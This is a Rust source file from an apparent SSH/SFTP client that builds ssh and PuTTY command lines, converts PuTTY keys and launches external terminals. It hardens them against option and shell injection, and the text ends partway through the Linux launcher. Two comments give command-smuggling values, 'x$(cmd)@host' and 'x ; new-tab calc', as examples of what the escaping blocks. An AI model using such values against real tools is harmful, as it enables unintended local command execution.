use std::path::{Path, PathBuf};
use std::process::Command;

use russh::keys::PrivateKey;
use russh::keys::ssh_key::LineEnding;
use russh::keys::ssh_key::sha2::{Digest, Sha256};

use crate::error::{AppError, ErrorDetail, coded};
use crate::models::{BastionConfig, ConnectionProfile};
use crate::sftp::host_key::{validate_ssh_host, validate_ssh_username};

/// Rejects a host or user name that `ssh` / PuTTY could misread (option injection, line breaks).
fn check_destination(role: &str, host: &str, user: Option<&str>) -> Result<(), ErrorDetail> {
    let invalid = |e: AppError| {
        coded(
            "terminal.destination_invalid",
            format!("Invalid address ({role})"),
        )
        .with("role", role)
        .with_cause(e)
    };
    validate_ssh_host(host).map_err(invalid)?;
    if let Some(u) = user {
        validate_ssh_username(u).map_err(invalid)?;
    }
    Ok(())
}

/// Résout les chemins commençant par `~/` vers le répertoire personnel de l'utilisateur.
pub fn resolve_home_path(path: &str) -> String {
    if let Some(stripped) = path.strip_prefix("~/") {
        if let Some(home) = dirs::home_dir() {
            return home.join(stripped).to_string_lossy().to_string();
        }
    }
    path.to_string()
}

/// Builds the `-o IdentityAgent=...` value for an agent socket or Windows named pipe.
///
/// OpenSSH splits `-o` values like a config line: the path is double-quoted (1Password's socket
/// lives under "Group Containers"), backslashes and quotes are escaped, and `%` is doubled
/// because OpenSSH expands `%` tokens in `IdentityAgent`.
pub fn identity_agent_option(socket: &str) -> String {
    let resolved = resolve_home_path(socket);
    let escaped = resolved
        .replace('\\', "\\\\")
        .replace('"', "\\\"")
        .replace('%', "%%");
    format!("IdentityAgent=\"{escaped}\"")
}

/// Échappe les apostrophes simples pour l'injection sécurisée dans une commande shell POSIX `cd '...'`.
pub fn escape_single_quotes(path: &str) -> String {
    path.replace('\'', "'\\''")
}

/// Échappe un argument pour le shell POSIX en l'entourant d'apostrophes simples.
pub fn posix_quote(arg: &str) -> String {
    format!("'{}'", arg.replace('\'', "'\\''"))
}

/// Échappe un argument pour PowerShell en l'entourant d'apostrophes simples.
///
/// PowerShell traite aussi les apostrophes typographiques `‘ ’ ‚ ‛` comme des délimiteurs de
/// chaîne : chacune est doublée comme `'`, sinon elle fermerait la chaîne et la suite serait
/// interprétée comme du code.
pub fn powershell_quote(arg: &str) -> String {
    let mut out = String::with_capacity(arg.len() + 2);
    out.push('\'');
    for c in arg.chars() {
        if matches!(c, '\'' | '\u{2018}' | '\u{2019}' | '\u{201A}' | '\u{201B}') {
            out.push(c);
        }
        out.push(c);
    }
    out.push('\'');
    out
}

#[derive(Debug, PartialEq, Eq)]
pub enum BastionRouting {
    JumpHost(String),
    ProxyCommand(String),
}

/// True when `[user@]host` holds no character a shell would interpret, so it can be written
/// unquoted in a `ProxyCommand` whatever shell runs it.
pub fn is_shell_safe_destination(target: &str) -> bool {
    !target.is_empty()
        && !target.starts_with('-')
        && target.chars().all(|c| {
            c.is_ascii_alphanumeric()
                || matches!(c, '.' | '_' | '-' | '+' | '@' | ':' | '[' | ']' | '%')
        })
}

/// Construit la spécification Jump Host / ProxyCommand pour le bastion.
pub fn build_bastion_routing(
    bastion: &BastionConfig,
    all_profiles: &[ConnectionProfile],
) -> Result<Option<BastionRouting>, ErrorDetail> {
    if !bastion.enabled {
        return Ok(None);
    }

    let b_prof = bastion
        .profile_id
        .as_ref()
        .and_then(|id| all_profiles.iter().find(|p| p.id == *id));

    let host = bastion
        .host
        .as_deref()
        .or_else(|| b_prof.and_then(|p| p.host.as_deref()))
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .ok_or_else(|| {
            coded(
                "config.bastion_host_required",
                "Invalid bastion configuration: no host",
            )
        })?;

    let user = bastion
        .username
        .as_deref()
        .or_else(|| b_prof.and_then(|p| p.username.as_deref()))
        .map(str::trim)
        .filter(|s| !s.is_empty());

    check_destination("bastion", host, user)?;

    let port = bastion
        .port
        .or_else(|| b_prof.and_then(|p| p.port))
        .unwrap_or(22);

    let key_path = bastion
        .key_path
        .as_deref()
        .or_else(|| b_prof.and_then(|p| p.key_path.as_deref()))
        .map(str::trim)
        .filter(|s| !s.is_empty());

    // Encadrement des adresses IPv6 littérales
    let host_bracketed = if host.contains(':') && !host.starts_with('[') {
        format!("[{host}]")
    } else {
        host.to_string()
    };

    // Si une clé privée spécifique est requise pour le bastion, passer par ProxyCommand
    // OpenSSH développe les tokens `%h`, `%p`, etc. Les `%` littéraux dans les chemins/hôtes doivent être doublés (`%%`).
    if let Some(kp) = key_path {
        let resolved_key = resolve_home_path(kp);
        let escaped_key = escape_single_quotes(&resolved_key).replace('%', "%%");
        let target = match user {
            Some(u) => format!("{u}@{host_bracketed}"),
            None => host_bracketed,
        };
        // OpenSSH runs ProxyCommand through a shell: `x$(cmd)@host` would run `cmd` locally.
        // Quoting depends on that shell (sh, cmd.exe...), so only plain names are accepted.
        if !is_shell_safe_destination(&target) {
            return Err(coded(
                "terminal.bastion_unsafe",
                format!(
                    "Bastion destination {target:?} contains characters refused with a bastion key"
                ),
            )
            .with("target", &target));
        }
        let escaped_target = target.replace('%', "%%");
        let proxy_cmd = format!("ssh -W %h:%p -i '{escaped_key}' -p {port} {escaped_target}");
        return Ok(Some(BastionRouting::ProxyCommand(proxy_cmd)));
    }

    // Sinon, syntaxe standard OpenSSH Jump Host (-J [user@]host[:port])
    let mut spec = String::new();
    if let Some(u) = user {
        spec.push_str(u);
        spec.push('@');
    }
    spec.push_str(&host_bracketed);
    if port != 22 && port != 0 {
        spec.push(':');
        spec.push_str(&port.to_string());
    }

    Ok(Some(BastionRouting::JumpHost(spec)))
}

/// Construit la liste des arguments pour le binaire OpenSSH `ssh`.
pub fn build_ssh_args(
    profile: &ConnectionProfile,
    all_profiles: &[ConnectionProfile],
    remote_path: Option<&str>,
) -> Result<Vec<String>, ErrorDetail> {
    if profile.storage_type != "sftp" {
        return Err(coded(
            "terminal.sftp_only",
            "Only SFTP profiles can be opened in a terminal",
        ));
    }

    let host = profile
        .host
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .ok_or_else(|| coded("config.host_empty", "The SFTP host is missing"))?;

    let username = profile
        .username
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty());
    check_destination("target", host, username)?;

    let port = profile.port.unwrap_or(22);

    let mut args = Vec::new();
    args.push("-p".to_string());
    args.push(port.to_string());

    if let Some(ref bastion) = profile.bastion {
        if let Some(routing) = build_bastion_routing(bastion, all_profiles)? {
            match routing {
                BastionRouting::JumpHost(spec) => {
                    args.push("-J".to_string());
                    args.push(spec);
                }
                BastionRouting::ProxyCommand(cmd) => {
                    args.push("-o".to_string());
                    args.push(format!("ProxyCommand={cmd}"));
                }
            }
        }
    }

    if let Some(sock) = profile
        .agent_socket
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        args.push("-o".to_string());
        args.push(identity_agent_option(sock));
    }

    if let Some(ref kp) = profile.key_path {
        let trimmed = kp.trim();
        if !trimmed.is_empty() {
            let resolved = resolve_home_path(trimmed);
            args.push("-i".to_string());
            args.push(resolved);
        }
    }

    // Dans la syntaxe OpenSSH (ssh [options] [user@]hostname [command]),
    // les options (-t) DOIVENT obligatoirement précéder la cible (hostname).
    let remote_dir = remote_path.filter(|path| !path.is_empty());
    if remote_dir.is_some() {
        args.push("-t".to_string());
    }

    let target = match username {
        Some(user) => format!("{user}@{host}"),
        None => host.to_string(),
    };
    // `--` ends option parsing: the destination can never be read as an option.
    args.push("--".to_string());
    args.push(target);

    // La commande distante suit le nom d'hôte cible.
    if let Some(path) = remote_dir {
        let escaped_path = escape_single_quotes(path);
        args.push(format!("cd '{}' && exec $SHELL -l", escaped_path));
    }

    Ok(args)
}

/// Formate la ligne de commande avec un quoting strict POSIX pour les scripts shells / macOS.
pub fn format_posix_command_line(args: &[String]) -> String {
    format_posix_command("ssh", args)
}

/// Like [`format_posix_command_line`] for any program; a program other than a plain word
/// (an absolute path) is quoted too.
pub fn format_posix_command(program: &str, args: &[String]) -> String {
    let mut parts = vec![if is_plain_word(program) {
        program.to_string()
    } else {
        posix_quote(program)
    }];
    for arg in args {
        parts.push(posix_quote(arg));
    }
    parts.join(" ")
}

/// Formate la ligne de commande pour PowerShell sous Windows (évite l'interpolation locale de $SHELL).
pub fn format_powershell_command_line(args: &[String]) -> String {
    format_powershell_command("ssh", args)
}

/// Like [`format_powershell_command_line`] for any program.
pub fn format_powershell_command(program: &str, args: &[String]) -> String {
    let program = if is_plain_word(program) {
        program.to_string()
    } else {
        powershell_quote(program)
    };
    let quoted_args: Vec<String> = args.iter().map(|a| powershell_quote(a)).collect();
    format!("& {program} @({})", quoted_args.join(", "))
}

/// True for a bare command name (`ssh`, `kubectl`) that needs no quoting in any shell.
fn is_plain_word(program: &str) -> bool {
    !program.is_empty()
        && program
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
}

/// Escapes arguments for `wt.exe`, which splits its whole command line on `;` into separate
/// subcommands (`new-tab`, `split-pane`...) even inside quoted arguments. A remote folder named
/// `x ; new-tab calc` would otherwise launch a local program. `\;` is wt's literal semicolon.
pub fn escape_wt_args(args: &[String]) -> Vec<String> {
    args.iter().map(|a| a.replace(';', "\\;")).collect()
}

/// Cherche un exécutable dans la variable d'environnement PATH.
pub fn find_in_path(cmd: &str) -> Option<PathBuf> {
    let path_var = std::env::var_os("PATH")?;
    for dir in std::env::split_paths(&path_var) {
        let candidate = dir.join(cmd);
        if candidate.is_file() {
            return Some(candidate);
        }
        #[cfg(target_os = "windows")]
        {
            if !cmd.to_lowercase().ends_with(".exe") {
                let candidate_exe = dir.join(format!("{cmd}.exe"));
                if candidate_exe.is_file() {
                    return Some(candidate_exe);
                }
            }
        }
    }
    None
}

// ---------------------------------------------------------------------------
// Clés PuTTY (.ppk)
// ---------------------------------------------------------------------------
// L'interface charge les clés via russh, qui lit le format PuTTY. Le binaire OpenSSH `ssh`
// (lancé par le terminal externe) ne le lit pas : `ssh -i cle.ppk` échoue avec
// « invalid format ». On fournit donc à `ssh` une copie de la clé au format OpenSSH.

/// Indique si le contenu d'une clé privée est au format PuTTY (`.ppk`).
pub fn is_ppk_contents(contents: &str) -> bool {
    contents.trim_start().starts_with("PuTTY-User-Key-File-")
}

/// Convertit une clé PuTTY au format OpenSSH.
///
/// Une clé chiffrée est déchiffrée avec `passphrase`, puis rechiffrée avec la même passphrase :
/// la copie écrite sur disque n'est jamais moins protégée que l'original.
/// `passphrase` n'est appelé que si la clé est chiffrée (évite une lecture inutile du trousseau).
/// Une erreur de lecture du trousseau est remontée telle quelle, distincte d'une passphrase absente.
pub fn ppk_to_openssh(
    contents: &str,
    passphrase: impl FnOnce() -> Result<Option<String>, ErrorDetail>,
) -> Result<impl std::ops::Deref<Target = String>, ErrorDetail> {
    let key = match PrivateKey::from_ppk(contents, None) {
        Ok(key) => key,
        Err(_) => {
            let pass = passphrase()?.filter(|p| !p.is_empty()).ok_or_else(|| {
                coded("terminal.ppk_passphrase_required", "The PuTTY key (.ppk) is protected by a passphrase that is not saved in the profile")
            })?;
            let key = PrivateKey::from_ppk(contents, Some(pass.clone())).map_err(|e| {
                coded(
                    "terminal.ppk_unreadable",
                    format!("Cannot read the PuTTY key (.ppk): {e}"),
                )
                .with("detail", e)
            })?;
            key.encrypt(&mut getrandom::SysRng, &pass).map_err(|e| {
                coded(
                    "terminal.ppk_conversion_failed",
                    format!("Cannot encrypt the converted key: {e}"),
                )
                .with("detail", e)
            })?
        }
    };
    // `to_openssh` renvoie un tampon effacé de la mémoire à sa libération.
    key.to_openssh(LineEnding::LF).map_err(|e| {
        coded(
            "terminal.ppk_conversion_failed",
            format!("Cannot convert the PuTTY key to OpenSSH: {e}"),
        )
        .with("detail", e)
    })
}

/// Écrit une clé privée lisible uniquement par l'utilisateur courant, de façon atomique.
///
/// Le contenu complet est d'abord écrit dans un fichier temporaire au nom aléatoire, créé en
/// exclusif (`create_new` : jamais à travers un lien symbolique), puis renommé sur `path`. Un
/// `ssh` lancé juste avant ne lit donc jamais une clé vide ou partielle, et un échec d'écriture
/// laisse la copie précédente intacte.
///
/// Sous Windows, le fichier temporaire reçoit, avant d'être rempli, une ACL réservée à
/// l'utilisateur courant : les ACL héritées du profil peuvent accorder l'accès à d'autres
/// comptes (un administrateur sur un poste géré), et OpenSSH refuse alors la clé (#93).
fn write_private_key_file(path: &Path, contents: &str) -> std::io::Result<()> {
    use std::io::Write;

    let dir = path.parent().unwrap_or_else(|| Path::new("."));
    let file_name = path
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    let tmp = dir.join(format!(".{file_name}.{:016x}.tmp", fastrand::u64(..)));

    let mut options = std::fs::OpenOptions::new();
    options.write(true).create_new(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.mode(0o600);
    }

    let result = options.open(&tmp).and_then(|mut file| {
        #[cfg(windows)]
        crate::win_acl::restrict_to_current_user(&tmp, false)?;
        file.write_all(contents.as_bytes())?;
        file.sync_all()?;
        drop(file);
        std::fs::rename(&tmp, path)
    });
    if result.is_err() {
        let _ = std::fs::remove_file(&tmp);
    }
    result
}

/// Crée `dir` et vérifie qu'il est privé : un vrai dossier (pas un lien symbolique), appartenant
/// à l'utilisateur courant, en mode `0700`. Toute vérification impossible est une erreur.
///
/// Sous Windows, son ACL est remplacée par une entrée unique, héritable, pour l'utilisateur
/// courant.
fn ensure_private_dir(dir: &Path) -> Result<(), ErrorDetail> {
    std::fs::create_dir_all(dir).map_err(|e| {
        coded(
            "terminal.ppk_conversion_failed",
            format!("Cannot create the converted keys folder: {e}"),
        )
        .with("detail", e)
    })?;
    let meta = std::fs::symlink_metadata(dir).map_err(|e| {
        coded(
            "terminal.ppk_conversion_failed",
            format!("Cannot check the converted keys folder: {e}"),
        )
        .with("detail", e)
    })?;
    if !meta.is_dir() {
        return Err(coded(
            "terminal.keys_folder_unsafe",
            format!(
                "The converted keys folder is not a folder: {}",
                dir.display()
            ),
        )
        .with("path", dir.display()));
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::{MetadataExt, PermissionsExt};
        // SAFETY: `geteuid` n'a pas de précondition et ne peut pas échouer.
        let uid = unsafe { libc::geteuid() };
        if meta.uid() != uid {
            return Err(coded(
                "terminal.keys_folder_unsafe",
                format!(
                    "The converted keys folder does not belong to the current user: {}",
                    dir.display()
                ),
            )
            .with("path", dir.display()));
        }
        std::fs::set_permissions(dir, std::fs::Permissions::from_mode(0o700)).map_err(|e| {
            coded(
                "terminal.ppk_conversion_failed",
                format!("Cannot protect the converted keys folder: {e}"),
            )
            .with("detail", e)
        })?;
    }
    #[cfg(windows)]
    crate::win_acl::restrict_to_current_user(dir, true).map_err(|e| {
        coded(
            "terminal.ppk_conversion_failed",
            format!("Cannot protect the converted keys folder: {e}"),
        )
        .with("detail", e)
    })?;
    Ok(())
}

/// Si `key_path` désigne une clé PuTTY, écrit sa version OpenSSH dans `out_dir` et renvoie
/// son chemin. Renvoie `None` pour toute autre clé (ou une clé illisible, que `ssh` signalera).
///
/// `out_dir` vaut `None` si aucun dossier privé n'est disponible : ce n'est une erreur que si
/// une clé PuTTY doit effectivement être convertie.
pub fn openssh_key_for(
    key_path: &str,
    out_dir: Option<&Path>,
    passphrase: impl FnOnce() -> Result<Option<String>, ErrorDetail>,
) -> Result<Option<PathBuf>, ErrorDetail> {
    let resolved = resolve_home_path(key_path.trim());
    let Ok(contents) = std::fs::read_to_string(&resolved) else {
        return Ok(None);
    };
    if !is_ppk_contents(&contents) {
        return Ok(None);
    }

    let out_dir = out_dir.ok_or_else(|| {
        coded(
            "terminal.no_cache_folder",
            "No user cache folder to convert the PuTTY key (.ppk)",
        )
    })?;
    let converted = ppk_to_openssh(&contents, passphrase)?;
    ensure_private_dir(out_dir)?;

    // Nom stable par clé source : chaque ouverture réécrit le même fichier au lieu d'en accumuler.
    let digest = Sha256::digest(resolved.as_bytes());
    let name: String = digest[..8].iter().map(|b| format!("{b:02x}")).collect();
    let out_path = out_dir.join(format!("orbit-ppk-{name}"));
    write_private_key_file(&out_path, &converted).map_err(|e| {
        coded(
            "terminal.ppk_conversion_failed",
            format!("Cannot write the converted key: {e}"),
        )
        .with("detail", e)
    })?;
    Ok(Some(out_path))
}

/// Dossier où sont écrites les copies OpenSSH des clés PuTTY. Pas de repli sur le dossier
/// temporaire partagé : une clé privée n'a rien à y faire.
fn converted_keys_dir() -> Option<PathBuf> {
    dirs::cache_dir().map(|d| d.join("orbit").join("terminal-keys"))
}

/// Lit un secret du trousseau : `Ok(None)` s'il est absent, `Err` si la lecture a échoué.
pub type SecretLookup<'a> = &'a dyn Fn(&str) -> Result<Option<String>, ErrorDetail>;

/// Renvoie une copie du profil où les clés PuTTY (cible et bastion) sont remplacées par leur
/// version OpenSSH. `passphrase_for` reçoit l'identifiant de trousseau du secret à lire ; il
/// n'est appelé que pour une clé PuTTY chiffrée.
pub fn prepare_profile_for_openssh(
    profile: &ConnectionProfile,
    all_profiles: &[ConnectionProfile],
    out_dir: Option<&Path>,
    passphrase_for: SecretLookup,
) -> Result<ConnectionProfile, ErrorDetail> {
    let mut prepared = profile.clone();

    if let Some(kp) = profile.key_path.as_deref().filter(|k| !k.trim().is_empty()) {
        if let Some(converted) = openssh_key_for(kp, out_dir, || passphrase_for(&profile.id))? {
            prepared.key_path = Some(converted.to_string_lossy().into_owned());
        }
    }

    if let Some(bastion) = prepared.bastion.as_mut().filter(|b| b.enabled) {
        let b_prof = bastion
            .profile_id
            .as_ref()
            .and_then(|id| all_profiles.iter().find(|p| p.id == *id));
        let key = bastion
            .key_path
            .clone()
            .or_else(|| b_prof.and_then(|p| p.key_path.clone()))
            .filter(|k| !k.trim().is_empty());
        if let Some(kp) = key {
            let secret_id = match &bastion.profile_id {
                Some(id) => id.clone(),
                None => format!("{}:bastion", profile.id),
            };
            if let Some(converted) = openssh_key_for(&kp, out_dir, || passphrase_for(&secret_id))? {
                bastion.key_path = Some(converted.to_string_lossy().into_owned());
            }
        }
    }

    Ok(prepared)
}

/// Lance le terminal externe selon le système d'exploitation de l'hôte.
///
/// `passphrase_for` lit un secret du trousseau (voir [`prepare_profile_for_openssh`]).
pub fn launch_terminal(
    profile: &ConnectionProfile,
    all_profiles: &[ConnectionProfile],
    remote_path: Option<&str>,
    passphrase_for: SecretLookup,
    exit_hint: &str,
) -> Result<(), ErrorDetail> {
    #[cfg(not(target_os = "macos"))]
    let _ = exit_hint; // Only the macOS launcher script waits for a key.

    // Valide hôte et utilisateur (injection d'options) avant tout lancement, PuTTY compris.
    build_ssh_args(profile, all_profiles, remote_path)?;

    // Arguments pour OpenSSH, avec les clés PuTTY converties. Un échec de conversion n'empêche
    // pas PuTTY (Windows), qui lit le .ppk d'origine.
    let openssh_args = prepare_profile_for_openssh(
        profile,
        all_profiles,
        converted_keys_dir().as_deref(),
        passphrase_for,
    )
    .and_then(|p| build_ssh_args(&p, all_profiles, remote_path));

    #[cfg(target_os = "macos")]
    {
        launch_macos(&format_posix_command_line(&openssh_args?), None, exit_hint)
    }

    #[cfg(target_os = "windows")]
    {
        launch_windows(profile, openssh_args, remote_path.is_some())
    }

    #[cfg(not(any(target_os = "macos", target_os = "windows")))]
    {
        launch_linux("ssh", &openssh_args?, None)
    }
}

/// Runs `program args...` in a new external terminal window (used for `kubectl`).
///
/// `path_env`, when given, becomes the `PATH` of the command, so the tools it starts (such
/// as kubeconfig credential plugins) are found even when the app was launched without the
/// user's shell `PATH`.
pub fn launch_command(
    program: &Path,
    args: &[String],
    path_env: Option<&std::ffi::OsStr>,
    exit_hint: &str,
) -> Result<(), ErrorDetail> {
    #[cfg(not(target_os = "macos"))]
    let _ = exit_hint; // Only the macOS launcher script waits for a key.
    let program = program.to_string_lossy();

    #[cfg(target_os = "macos")]
    {
        launch_macos(&format_posix_command(&program, args), path_env, exit_hint)
    }

    #[cfg(target_os = "windows")]
    {
        let _ = path_env; // Windows apps get the full user PATH.
        launch_windows_command(&program, args)
    }

    #[cfg(not(any(target_os = "macos", target_os = "windows")))]
    {
        launch_linux(&program, args, path_env)
    }
}

// ---------------------------------------------------------------------------
// Adaptateur macOS
// ---------------------------------------------------------------------------
#[cfg(target_os = "macos")]
fn launch_macos(
    posix_cmd: &str,
    path_env: Option<&std::ffi::OsStr>,
    exit_hint: &str,
) -> Result<(), ErrorDetail> {
    let iterm_available = PathBuf::from("/Applications/iTerm.app").exists()
        || dirs::home_dir()
            .map(|h| h.join("Applications/iTerm.app").exists())
            .unwrap_or(false);

    let path_line = path_env
        .map(|p| format!("PATH={}; export PATH\n", posix_quote(&p.to_string_lossy())))
        .unwrap_or_default();

    // Méthode 1 (Privilégiée) : Lancement natif via script .command avec `open`
    // Cette approche évite l'erreur AppleEvents -1743 (TCC / Privacy Automation)
    let temp_dir = std::env::temp_dir();
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let script_filename = format!("orbit-ssh-{}-{now}.command", std::process::id());
    let script_path = temp_dir.join(script_filename);

    let hint = posix_quote(exit_hint);
    let script_content = format!(
        "#!/bin/sh\n\
        rm -f \"$0\"\n\
        {path_line}\
        {posix_cmd}\n\
        STATUS=$?\n\
        if [ $STATUS -ne 0 ]; then\n\
            echo \"\"\n\
            echo \"[exit $STATUS]\"\n\
            printf '%s\\n' {hint}\n\
            read -r _\n\
        fi\n"
    );

    // O_CREAT | O_EXCL via create_new(true) empêche formellement de suivre un lien symbolique préexistant
    #[cfg(unix)]
    {
        use std::fs::OpenOptions;
        use std::io::Write;
        use std::os::unix::fs::OpenOptionsExt;

        let mut file = OpenOptions::new()
            .write(true)
            .create_new(true)
            .mode(0o700)
            .open(&script_path)
            .map_err(|e| {
                coded(
                    "terminal.script_failed",
                    format!("Cannot create the Terminal script: {e}"),
                )
                .with("detail", e)
            })?;

        file.write_all(script_content.as_bytes()).map_err(|e| {
            coded(
                "terminal.script_failed",
                format!("Cannot write the Terminal script: {e}"),
            )
            .with("detail", e)
        })?;
    }

    // Si iTerm2 est présent, tenter avec iTerm
    if iterm_available {
        if let Ok(mut child) = Command::new("open")
            .arg("-a")
            .arg("iTerm")
            .arg(&script_path)
            .spawn()
        {
            if let Ok(status) = child.wait() {
                if status.success() {
                    return Ok(());
                }
            }
        }
    }

    // Ouvrir avec Terminal.app via `open -a Terminal`
    if let Ok(mut child) = Command::new("open")
        .arg("-a")
        .arg("Terminal")
        .arg(&script_path)
        .spawn()
    {
        if let Ok(status) = child.wait() {
            if status.success() {
                return Ok(());
            }
        }
    }

    // Fallback `open <script>` (ouvre avec l'application par défaut pour .command)
    if let Ok(mut child) = Command::new("open").arg(&script_path).spawn() {
        if let Ok(status) = child.wait() {
            if status.success() {
                return Ok(());
            }
        }
    }

    // Méthode 2 : Fallback AppleScript si disponible et autorisé. Le PATH demandé est exporté
    // comme dans le script .command (plugins d'identifiants de kubectl).
    let fallback_cmd = format!("{}{posix_cmd}", path_line.replace('\n', " "));
    let escaped_cmd = fallback_cmd.replace('\\', "\\\\").replace('"', "\\\"");
    let script = format!(
        "tell application \"Terminal\"\n\
            activate\n\
            do script \"{escaped_cmd}\"\n\
        end tell"
    );
    if let Ok(mut child) = Command::new("osascript").arg("-e").arg(&script).spawn() {
        if let Ok(status) = child.wait() {
            if status.success() {
                return Ok(());
            }
        }
    }

    Err(coded(
        "terminal.launch_failed_macos",
        "Cannot open a macOS terminal (open and osascript failed)",
    ))
}

// ---------------------------------------------------------------------------
// Adaptateur Windows
// ---------------------------------------------------------------------------
#[cfg(target_os = "windows")]
fn launch_windows(
    profile: &ConnectionProfile,
    openssh_args: Result<Vec<String>, ErrorDetail>,
    has_remote_path: bool,
) -> Result<(), ErrorDetail> {
    // Priorité 1 : Windows Terminal (`wt.exe -d . ssh ...`)
    let wt_found = find_in_path("wt").is_some()
        || dirs::data_local_dir()
            .map(|d| d.join("Microsoft\\WindowsApps\\wt.exe").exists())
            .unwrap_or(false);

    if let (true, Ok(ssh_args)) = (wt_found, &openssh_args) {
        let mut cmd = Command::new("wt.exe");
        cmd.args(["-d", "."])
            .arg("ssh")
            .args(escape_wt_args(ssh_args));
        if cmd.spawn().is_ok() {
            return Ok(());
        }
    }

    // Priorité 2 : PuTTY (`putty.exe -ssh -P <port> -l <user> -i <key> <host>`)
    // PuTTY lit le .ppk d'origine : il reçoit le profil non converti, même si la conversion
    // pour OpenSSH a échoué (passphrase non enregistrée par exemple).
    // NOTA : PuTTY ne supporte pas -J ni l'allocation de shell avec commande distante.
    // Si un bastion ou un dossier distant est requis, on bascule vers OpenSSH PowerShell.
    let bastion_active = profile.bastion.as_ref().map(|b| b.enabled).unwrap_or(false);
    if !bastion_active && !has_remote_path {
        let putty_candidates = [
            find_in_path("putty"),
            Some(PathBuf::from("C:\\Program Files\\PuTTY\\putty.exe")),
            Some(PathBuf::from("C:\\Program Files (x86)\\PuTTY\\putty.exe")),
        ];
        let putty_path = putty_candidates.into_iter().flatten().find(|p| p.exists());

        if let Some(putty_bin) = putty_path {
            let mut cmd = Command::new(putty_bin);
            cmd.arg("-ssh");
            let port = profile.port.unwrap_or(22);
            cmd.args(["-P", &port.to_string()]);

            if let Some(ref u) = profile.username {
                let trimmed = u.trim();
                if !trimmed.is_empty() {
                    cmd.args(["-l", trimmed]);
                }
            }

            if let Some(ref kp) = profile.key_path {
                let trimmed = kp.trim();
                if !trimmed.is_empty() {
                    cmd.args(["-i", &resolve_home_path(trimmed)]);
                }
            }

            if let Some(ref h) = profile.host {
                cmd.arg(h.trim());
            }

            if cmd.spawn().is_ok() {
                return Ok(());
            }
        }
    }

    // Fallback : PowerShell avec arguments littéraux (évite l'expansion locale de $SHELL)
    // Sans PuTTY, l'échec de conversion de la clé est l'erreur à afficher.
    let ssh_args = openssh_args?;
    let ps_cmd = format_powershell_command_line(&ssh_args);
    if Command::new("powershell.exe")
        .args(["-NoExit", "-Command", &ps_cmd])
        .spawn()
        .is_ok()
    {
        return Ok(());
    }

    Err(coded(
        "terminal.launch_failed_putty",
        "Cannot start a terminal (Windows Terminal, PuTTY or PowerShell required)",
    ))
}

/// Opens `program args...` in Windows Terminal, or PowerShell when it is missing.
#[cfg(target_os = "windows")]
fn launch_windows_command(program: &str, args: &[String]) -> Result<(), ErrorDetail> {
    let wt_found = find_in_path("wt").is_some()
        || dirs::data_local_dir()
            .map(|d| d.join("Microsoft\\WindowsApps\\wt.exe").exists())
            .unwrap_or(false);
    if wt_found {
        let mut cmd = Command::new("wt.exe");
        cmd.args(["-d", "."])
            .arg(program.replace(';', "\\;"))
            .args(escape_wt_args(args));
        if cmd.spawn().is_ok() {
            return Ok(());
        }
    }
    let ps_cmd = format_powershell_command(program, args);
    if Command::new("powershell.exe")
        .args(["-NoExit", "-Command", &ps_cmd])
        .spawn()
        .is_ok()
    {
        return Ok(());
    }
    Err(coded(
        "terminal.launch_failed_windows",
        "Cannot start a terminal (Windows Terminal or PowerShell required)",
    ))
}

// ---------------------------------------------------------------------------
// Adaptateur Linux & Unix
// ---------------------------------------------------------------------------
/// Émulateurs essayés dans l'ordre quand `$TERMINAL` n'est pas défini ou échoue.
pub const LINUX_TERMINALS: &[&str] = &[
    "x-terminal-emulator",
    "gnome-terminal",
    "ptyxis",
    "kgx",
    "konsole",
    "kitty",
    "alacritty",
    "wezterm",
    "ghostty",
    "foot",
    "xfce4-terminal",
    "terminator",
    "xterm",
];

/// Arguments à placer entre l'émulateur et la commande `ssh ...` : chaque terminal a sa propre
/// syntaxe pour exécuter une commande. `bin` peut être un chemin absolu.
pub fn linux_terminal_exec_args(bin: &str) -> &'static [&'static str] {
    let name = Path::new(bin)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or(bin);
    match name {
        "gnome-terminal" | "ptyxis" | "kgx" => &["--"],
        "wezterm" => &["start", "--"],
        "kitty" | "foot" => &[],
        "xfce4-terminal" | "terminator" => &["-x"],
        _ => &["-e"],
    }
}

/// Splits a command line the way a POSIX shell would for words: `'...'` is literal, `"..."`
/// keeps `\` escapes for `"`, `\`, `$` and `` ` ``, and `\` escapes one character outside
/// quotes. Nothing is expanded. Returns `None` for an unterminated quote or trailing `\`.
pub fn split_command_line(line: &str) -> Option<Vec<String>> {
    let mut words = Vec::new();
    let mut current = String::new();
    let mut in_word = false;
    let mut chars = line.chars();
    while let Some(c) = chars.next() {
        match c {
            '\'' => {
                in_word = true;
                loop {
                    match chars.next()? {
                        '\'' => break,
                        ch => current.push(ch),
                    }
                }
            }
            '"' => {
                in_word = true;
                loop {
                    match chars.next()? {
                        '"' => break,
                        '\\' => match chars.next()? {
                            ch @ ('"' | '\\' | '$' | '`') => current.push(ch),
                            ch => {
                                current.push('\\');
                                current.push(ch);
                            }
                        },
                        ch => current.push(ch),
                    }
                }
            }
            '\\' => {
                in_word = true;
                current.push(chars.next()?);
            }
            ch if ch.is_whitespace() => {
                if in_word {
                    words.push(std::mem::take(&mut current));
                    in_word = false;
                }
            }
            ch => {
                in_word = true;
                current.push(ch);
            }
        }
    }
    if in_word {
        words.push(current);
    }
    Some(words)
}

#[cfg(not(any(target_os = "macos", target_os = "windows")))]
fn spawn_linux_terminal(
    bin: &str,
    extra: &[&str],
    program: &str,
    args: &[String],
    path_env: Option<&std::ffi::OsStr>,
) -> bool {
    let mut cmd = Command::new(bin);
    cmd.args(extra)
        .args(linux_terminal_exec_args(bin))
        .arg(program)
        .args(args);
    if let Some(path) = path_env {
        cmd.env("PATH", path);
    }
    cmd.spawn().is_ok()
}

#[cfg(not(any(target_os = "macos", target_os = "windows")))]
fn launch_linux(
    program: &str,
    args: &[String],
    path_env: Option<&std::ffi::OsStr>,
) -> Result<(), ErrorDetail> {
